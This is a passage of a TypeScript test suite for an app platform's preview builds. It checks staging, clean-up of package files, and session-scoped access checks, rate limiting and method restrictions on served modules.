      const { id: app } = await builder.api.apps.create({ name: "Desk" });
      const { cssSha, code } = await withPackageAssets(app, builder.userId);
      // Of a graph no approval stands for: revoked.
      const revoked = {
        ...code,
        modules: { "app~desk": 'export default "later";\n' },
        addresses: { "app~desk": "8".repeat(64) },
        packageGraph: "5".repeat(64),
      };
      // Both held in the scope of the App's preview (`previewFrame`).
      const scope = "a".repeat(64);
      const first = `${"d".repeat(55)}efefefefe`;
      const later = `${"d".repeat(54)}efefefefef`;
      await stageFrame(env, first, code, { app, scope });
      await stageFrame(env, later, revoked, { app, scope });
      const stagedAgain = await stageFrame(env, first, code, { app, scope });
      const response = await pageModuleResponse(
        env,
        { app, draft: true },
        new URL(`https://app.example/_app/${scope}/${cssSha}.css`),
        inForce({ app, draft: true })
      );
      await response?.body?.cancel();

      expect({ stagedAgain, served: response?.status }).toStrictEqual({
        stagedAgain: false,
        served: 200,
      });
    });

    it("lets go of the marks of a preview's build's package files with its modules once its object lets go of it, but those the build it keeps uses", async () => {
      const builder = await signedInApi(idp, "builder");
      const { id } = await builder.api.apps.create({ name: "Desk" });
      const app = appIdSchema.parse(id);
      const { cssSha, pngSha, svgSha, code } = await withPackageAssets(
        app,
        builder.userId
      );
      // The build kept after it: its stylesheet, none of its images.
      const keptCode = {
        ...code,
        modules: { "app~desk": 'export default "kept";\n' },
        addresses: { "app~desk": "8".repeat(64) },
        packages: Object.fromEntries(
          Object.entries(code.packages).filter(
            ([address]) => address === packageAddress || address === cssSha
          )
        ),
      };
      const noted = new Map<string, readonly string[]>();
      const staging = (artifact: string, names: readonly string[]): void => {
        noted.set(artifact, names);
      };
      const letGo = await stagedPreview(
        env,
        app,
        {
          code,
          pages: ["/"],
          artifact: "1".repeat(64),
          packagesManifest: null,
        },
        { updates: true, staging }
      );
      const kept = await stagedPreview(
        env,
        app,
        {
          code: keptCode,
          pages: ["/"],
          artifact: "2".repeat(64),
          packagesManifest: null,
        },
        { updates: true, staging }
      );
      // As the App's object keeps the one and lets go of the other, past
      // the time a frame handed it may load it.
      const due = await runInDurableObject(
        previewOf(app),
        (_instance, state) => {
          const results = new PreviewResults(
            state.storage,
            async () => {
              await Promise.resolve();
            },
            () => {}
          );
          results.keep(
            {
              revision: 1,
              artifact: kept.artifact,
              refresh: refreshOf(
                1,
                { code: keptCode, pages: ["/"] },
                undefined,
                kept
              ),
              assets: packageAssetNames(keptCode.packages),
              graphs: [],
              kitEntries: 0,
            },
            results.begin()
          );
          results.scheduleDelete(
            letGo.artifact,
            noted.get(letGo.artifact) ?? [],
            0
          );
          return results.dueDeletes(Date.now());
        }
      );
      if (due !== undefined) {
        await deletePreviewBuilds(env, app, due);
      }
      const scope = await previewScope(app);
      const staged = async (name: string): Promise<boolean> =>
        (await env.FILES.head(`page-modules/${scope}/${name}`)) !== null;

      expect({
        stylesheet: await staged(`${cssSha}.css`),
        image: await staged(`${pngSha}.png`),
        drawing: await staged(`${svgSha}.svg`),
        keptModule: await staged(`${"8".repeat(64)}.js`),
        module: await staged(`${"9".repeat(64)}.js`),
      }).toStrictEqual({
        stylesheet: true,
        image: false,
        drawing: false,
        keptModule: true,
        module: false,
      });
    });

    it("trusts a preview's staged build naming the builder's files only for a quarter of how long they are kept, and one naming none at any age", async () => {
      const builder = await signedInApi(idp, "builder");
      const { id: app } = await builder.api.apps.create({ name: "Desk" });
      const { code } = await withPackageFile(app, builder.userId);
      const { packages: _none, packageGraph: _graph, ...own } = code;
      const plain = {
        ...own,
        modules: { "app~desk": "export default 1;\n" },
        packages: {},
      };
      // Each held in a scope of the App's preview (`previewFrame`).
      const scope = "a".repeat(64);
      const named = `${"d".repeat(59)}eeeef`;
      const none = `${"d".repeat(59)}eeeee`;
      await stageFrame(env, named, code, { app, scope });
      await stageFrame(env, none, plain, { app, scope });
      expect({
        named: [
          await trusted(named, packageFilesVouchMs - hour),
          await trusted(named, packageFilesVouchMs + hour),
        ],
        none: [
          await trusted(none, packageFilesVouchMs - hour),
          await trusted(none, packageFilesVouchMs + hour),
        ],
      }).toStrictEqual({ named: [true, false], none: [true, true] });
    });

    it("refuses to stage a build where a package's file has an App module's address, and serves nothing under it", async () => {
      const builder = await signedInApi(idp, "builder");
      const { id: app } = await builder.api.apps.create({ name: "Desk" });
      const text = 'export const greeting = "hello";\n';
      const bytes = new TextEncoder().encode(text);
      const sha256 = await sha256HexOfBytes(bytes);
      await env.FILES.put(packageFileKey(sha256), bytes, { sha256 });
      // The page's own module, at the address of the package's file.
      const address = "c".repeat(64);
      const artifact = `${"d".repeat(60)}eeef`;
      const code = {
        entry: "app~desk",
        runtime: "app~desk",
        modules: { "app~desk": "export default 1;\n" },
        addresses: { "app~desk": address },
        packages: { [address]: { sha256, size: bytes.byteLength } },
        ...noKit,
        css: "",
      };
      const staging = await stageFrame(env, artifact, code, { app })
        .then(() => "staged")
        .catch(() => "refused");
      const listed = await env.FILES.list({
        prefix: `page-modules/${artifact}/`,
      });
      const opened = await loadFrame(
        await openedStaged(await sessionOf(builder.session), app, artifact)
      );
      expect({
        staging,
        manifest: await env.FILES.head(frameKey(artifact)),
        kept: listed.objects.map(({ key }) => key),
        opened,
      }).toStrictEqual({
        staging: "refused",
        manifest: null,
        kept: [],
        opened: null,
      });
    });

    it("opens a page's frame or a preview's for Grasp staff as for an admin, each ask on record", async () => {
      const builder = await signedInApi(idp, "builder");
      const { app } = await deskDraft(builder);
      const session = await signedIn(idp, "grasp-staff", staffPerson());
      const { core } = await openRpc(session);
      const staff = core.authenticate();
      const answers: string[] = [];
      const events = await auditedDuring(
        async () => {
          answers.push(
            await outcome(staff.pages.open(app)),
            await outcome(staff.apps.preview.open(app))
          );
        },
        { staffAccesses: true }
      );
      expect({ answers, surfaces: staffSurfaces(events) }).toStrictEqual({
        answers: ["ok", "ok"],
        surfaces: ["pages.open", "appPreview.open"],
      });
    });

    it("serves a module privately, kept for as long as caches keep anything, as its address is its content", async () => {
      const builder = await signedInApi(idp, "builder");
      const { app } = await deskDraft(builder);
      const frame = await framed(await builder.api.apps.preview.open(app));
      const own = modulePartsOf(pageModuleOf(frame));
      const { origin } = new URL(frame.page.entry);
      const [served, missing] = await Promise.all([
        fromFrame(`${origin}${modulePath(own)}`, frame.cookie),
        // A hash kept nowhere.
        fromFrame(
          `${origin}${modulePath({ ...own, hash: "0".repeat(64) })}`,
          frame.cookie
        ),
      ]);
      expect({
        served: headersOf(served),
        missing: headersOf(missing),
      }).toStrictEqual({
        served: { status: 200, cache: "private, max-age=31536000, immutable" },
        missing: { status: 404, cache: "no-store" },
      });
    });

    it("answers only a read of a module, its whole or its headers: any other method is refused", async () => {
      const builder = await signedInApi(idp, "builder");
      const { app } = await deskDraft(builder);
      const frame = await framed(await builder.api.apps.preview.open(app));
      const address = `${new URL(frame.page.entry).origin}${modulePath(
        modulePartsOf(pageModuleOf(frame))
      )}`;
      const statusOf = async (method: string): Promise<number> => {
        const response = await routedTo(
          address,
          {
            cookie: frame.cookie,
            "sec-fetch-site": "same-origin",
            "sec-fetch-dest": "script",
          },
          {
            method,
            ...(method === "POST" || method === "PUT" ? { body: "x" } : {}),
          }
        );
        await response.body?.cancel();
        return response.status;
      };
      const statuses: Record<string, number> = {};
      for (const method of ["GET", "HEAD", "POST", "PUT", "DELETE"]) {
        // oxlint-disable-next-line no-await-in-loop -- one ask after another
        statuses[method] = await statusOf(method);
      }

      expect(statuses).toStrictEqual({
        GET: 200,
        HEAD: 200,
        POST: 405,
        PUT: 405,
        DELETE: 405,
      });
    });

    it("serves a session's modules for a moment on the check that let it in, without reading it again, then reads it again", async () => {
      const builder = await signedInApi(idp, "builder");
      const { app } = await deskDraft(builder);
      const frame = await framed(await builder.api.apps.preview.open(app));
      const own = modulePartsOf(pageModuleOf(frame));
      // Its start's own checks behind it; the clock stopped from here, so
      // what a check holds for is exact (apps/pages/address-route.ts
      // `moduleChecks`).
      pastModuleChecks();
      const first = await asked(frame, own);
      // Signed out: a read of who asks would refuse it now.
      await callAuth("/sign-out", builder.session, {});
      const withinMoment = await asked(frame, own);
      vi.setSystemTime(Date.now() + moduleCheckMs - 1);
      const lastMoment = await asked(frame, own);
      vi.setSystemTime(Date.now() + 1);
      const pastMoment = await asked(frame, own);

      expect({ first, withinMoment, lastMoment, pastMoment }).toStrictEqual({
        first: 200,
        withinMoment: 200,
        lastMoment: 200,
        pastMoment: 403,
      });
    });

    it("keeps a check that let a session in for that session alone: another session of the same person reads its own", async () => {
      const builder = await signedInApi(idp, "builder");
      const { app } = await deskDraft(builder);
      const frame = await framed(await builder.api.apps.preview.open(app));
      // The same person, signed in again: a session of its own.
      const again = await signedIn(idp, "microsoft", builder.person);
      const { core } = await openRpc(again);
      const otherFrame = await framed(
        await core.authenticate().apps.preview.open(app)
      );
      const own = modulePartsOf(pageModuleOf(frame));
      pastModuleChecks();
      const first = await asked(frame, own);
      await callAuth("/sign-out", again, {});

      expect({
        first,
        own: await asked(frame, own),
        otherSession: await asked(otherFrame, own),
      }).toStrictEqual({ first: 200, own: 200, otherSession: 403 });
    });

    it("reads nothing from storage for a session it refuses, and stops one that asks again and again as asking more than it may", async () => {
      const builder = await signedInApi(idp, "builder");
      const { app } = await deskDraft(builder);
      const frame = await framed(await builder.api.apps.preview.open(app));
      const own = modulePartsOf(pageModuleOf(frame));
      await callAuth("/sign-out", builder.session, {});
      // Past what was kept as it loaded; the clock stopped from here.
      pastModuleChecks();
      let reads = 0;
      const get = env.FILES.get.bind(env.FILES);
      Reflect.set(
        env.FILES,
        "get",
        async (key: string, options?: R2GetOptions) => {
          reads += 1;
          return await get(key, options);
        }
      );
      const statuses: number[] = [];
      try {
        for (let ask = 0; ask <= platformLimits.browserRequestBurst; ask += 1) {
          // oxlint-disable-next-line no-await-in-loop -- one ask after another
          statuses.push(await asked(frame, own));
        }
      } finally {
        Reflect.set(env.FILES, "get", get);
      }

      expect({
        reads,
        first: statuses[0],
        last: statuses.at(-1),
        answers: [...new Set(statuses)],
      }).toStrictEqual({
        reads: 0,
        first: 403,
        last: 429,
        answers: [403, 429],
      });
    });

    it("loads a frame's modules, its asker's check kept, without counting them among the person's requests", async () => {
      const builder = await signedInApi(idp, "builder");
      const { app } = await deskDraft(builder);
      const frame = await framed(await builder.api.apps.preview.open(app));
      const own = modulePartsOf(pageModuleOf(frame));
      pastModuleChecks();
      const statuses: number[] = [];
      for (
        let ask = 0;
        ask < 2 * platformLimits.browserRequestBurst;
        ask += 1
      ) {
        // oxlint-disable-next-line no-await-in-loop -- one ask after another
        statuses.push(await asked(frame, own));
      }

      expect([...new Set(statuses)]).toStrictEqual([200]);
    });

    it("loads a frame's modules all asked at once, before any check of its asker is kept, even with the request budget already spent", async () => {
      const builder = await signedInApi(idp, "builder");
      const { app } = await deskDraft(builder);
      const frame = await framed(await builder.api.apps.preview.open(app));
      const own = modulePartsOf(pageModuleOf(frame));
      // Nothing kept: advance past module checks FIRST, then spend every
      // request token at that timestamp so even a single upfront charge
      // during the 40-request cold burst would return 429.
      pastModuleChecks();
      const host = appObject(env, appIdSchema.parse(app));
      for (let spent = 0; spent <= platformLimits.browserRequestBurst;) {
        // oxlint-disable-next-line no-await-in-loop -- until none is left
        spent = (await host.admitRequest(builder.userId))
          ? spent + 1
          : Infinity;
      }
      const statuses = await Promise.all(
        Array.from(
          { length: 2 * platformLimits.browserRequestBurst },
          async () => await asked(frame, own)
        )
      );

      expect([...new Set(statuses)]).toStrictEqual([200]);
    });

    it("loads the modules a frame asks for once it entered on the read of who asks its entry made, counting none", async () => {
      const builder = await signedInApi(idp, "builder");
      const { app } = await deskDraft(builder);
      const own = modulePartsOf(
        pageModuleOf(await framed(await builder.api.apps.preview.open(app)))
      );
      // Past what its first frame's modules kept: only the entry reads who
      // asks from here.
      pastModuleChecks();
      const frame = await enteredFrame(
        await builder.api.apps.preview.open(app)
      );
      // Every request the person may make of the App's pages spent, and a
      // read of who asks would refuse them now.
      const host = appObject(env, appIdSchema.parse(app));
      for (let spent = 0; spent <= platformLimits.browserRequestBurst;) {
        // oxlint-disable-next-line no-await-in-loop -- until none is left
        spent = (await host.admitRequest(builder.userId))
          ? spent + 1
          : Infinity;
      }
      await callAuth("/sign-out", builder.session, {});
      const response = await fromFrame(
        `${frame.address}${modulePath(own)}`,
        frame.cookie
      );
      await response.body?.cancel();

      expect(response.status).toBe(200);
    });

    it("bounds a cold refused burst, gates subsequent retries with zero D1 reads across sessions of the same user, and throttles bogus module paths up front", async () => {
      const builder = await signedInApi(idp, "builder");
      const otherSession = await signedIn(idp, "microsoft", builder.person);
      const otherRpc = await openRpc(otherSession);
      const { app } = await deskDraft(builder);
      const frame = await framed(await builder.api.apps.preview.open(app));
      const otherFrame = await framed(
        await otherRpc.core.authenticate().apps.preview.open(app)
      );
      const own = modulePartsOf(pageModuleOf(frame));
      await callAuth("/sign-out", builder.session, {});
      await callAuth("/sign-out", otherSession, {});
      pastModuleChecks();
      let files = 0;
      let batches = 0;
      const get = env.FILES.get.bind(env.FILES);
      const batch = env.DB.batch.bind(env.DB);
      Reflect.set(
        env.FILES,
        "get",
        async (key: string, options?: R2GetOptions) => {
          files += 1;
          return await get(key, options);
        }
      );
      Reflect.set(
        env.DB,
        "batch",
        async (statements: D1PreparedStatement[]) => {
          batches += 1;
          return await batch(statements);
        }
      );
      try {
        const count = 2 * platformLimits.browserRequestBurst;
        const atOnce = await Promise.all(
          Array.from({ length: count }, async () => await asked(frame, own))
        );
        const readAtOnce = batches;
        // Same session and a second signed-out session of the same user
        // share one per-user refused gate and hit 429 with zero D1 reads.
        const again = await asked(frame, own);
        const fromOtherSession = await asked(otherFrame, own);
        // Bogus `/_app/*` path charges up front and hits 429 with zero D1 reads.
        const bogusResponse = await fromFrame(
          `${new URL(frame.page.entry).origin}/_app/not-a-module`,
          frame.cookie
        );
        await bogusResponse.body?.cancel();

        expect({
          files,
          answers: [...new Set(atOnce)].toSorted((a, b) => a - b),
          refusedWithinBurst:
            atOnce.filter((status) => status === 403).length <=
            platformLimits.browserRequestBurst,
          readAtOnceBounded: readAtOnce <= count,
          again,
          fromOtherSession,
          bogus: bogusResponse.status,
          readAfter: batches - readAtOnce,
        }).toStrictEqual({
          files: 0,
          answers: [403, 429],
          refusedWithinBurst: true,
          readAtOnceBounded: true,
          again: 429,
          fromOtherSession: 429,
          bogus: 429,
          readAfter: 0,
        });
      } finally {
        Reflect.set(env.FILES, "get", get);
        Reflect.set(env.DB, "batch", batch);
      }
    });

    it("throttles unrecognized module paths up front for an uncached caller not yet in callerRefusals", async () => {
      const builder = await signedInApi(idp, "builder");
      const { app } = await deskDraft(builder);
      const frame = await framed(await builder.api.apps.preview.open(app));
      pastModuleChecks();
      const host = appObject(env, appIdSchema.parse(app));
      for (let spent = 0; spent <= platformLimits.browserRequestBurst;) {
        // oxlint-disable-next-line no-await-in-loop -- until none is left
        spent = (await host.admitRequest(builder.userId))
          ? spent + 1
          : Infinity;
      }
      let batches = 0;
      const batch = env.DB.batch.bind(env.DB);
      Reflect.set(
        env.DB,
        "batch",
        async (statements: D1PreparedStatement[]) => {
          batches += 1;
          return await batch(statements);
        }
      );
      try {
        const response = await fromFrame(
          `${new URL(frame.page.entry).origin}/_app/not-a-module`,
          frame.cookie
        );
        await response.body?.cancel();

        expect({ status: response.status, batches }).toStrictEqual({
          status: 429,
          batches: 0,
        });
      } finally {
        Reflect.set(env.DB, "batch", batch);
      }
    });

    it("lets a module found gone drop its build's manifest only as often as its person may ask", async () => {
      const artifact = "c".repeat(64);
      const code = {
        entry: "app~desk",
        runtime: "app~desk",
        modules: {
          "app~desk": "export default 1;\n",
          "app~gone": "export default 2;\n",
        },
        addresses: { "app~desk": "1".repeat(64), "app~gone": "2".repeat(64) },
        packages: {},
        ...noKit,
        css: "",
      };
      const builder = await signedInApi(idp, "builder");
      const { id: app } = await builder.api.apps.create({ name: "Desk" });
      await stageFrame(env, artifact, code, { app });
      const frame = await framed(
        await openedStaged(await sessionOf(builder.session), app, artifact)
      );
      const gone = frame.addresses["app~gone"] ?? "";
      await env.FILES.delete(moduleKeyOf(gone));
      pastModuleChecks();
      // Who asks read, and kept.
      const first = await asked(
        frame,
        modulePartsOf(frame.addresses["app~desk"] ?? "")
      );
      // Every request the person may make of the App's pages spent.
      const host = appObject(env, appIdSchema.parse(app));
      for (let spent = 0; spent <= platformLimits.browserRequestBurst;) {
        // oxlint-disable-next-line no-await-in-loop -- until none is left
        spent = (await host.admitRequest(builder.userId))
          ? spent + 1
          : Infinity;
      }
      const whileSpent = await asked(frame, modulePartsOf(gone));
      const keptWhileSpent = await env.FILES.head(frameKey(artifact));
      // A minute on, its requests back.
      vi.setSystemTime(Date.now() + 60_000);
      const once = await asked(frame, modulePartsOf(gone));

      expect({
        first,
        whileSpent,
        keptWhileSpent: keptWhileSpent !== null,
        once,
        dropped: (await env.FILES.head(frameKey(artifact))) === null,
      }).toStrictEqual({
        first: 200,
        whileSpent: 404,
        keptWhileSpent: true,
        once: 404,
        dropped: true,
      });
    });

    it("never keeps a refusal: a session refused is let in at its next ask once it may be", async () => {
      const builder = await signedInApi(idp, "builder");
      const { app } = await deskDraft(builder);
      const frame = await framed(await builder.api.apps.preview.open(app));
      const own = modulePartsOf(pageModuleOf(frame));
      const archived = async (at: Date | null): Promise<void> => {
        await env.DB.prepare("UPDATE apps SET archived_at = ? WHERE id = ?")
          .bind(at?.getTime() ?? null, app)
          .run();
      };
      pastModuleChecks();
      await archived(new Date());
      const whileArchived = await asked(frame, own);
      await archived(null);

      expect({
        whileArchived,
        // The same moment: nothing kept of the refusal.
        restored: await asked(frame, own),
      }).toStrictEqual({ whileArchived: 403, restored: 200 });
    });
  }
);
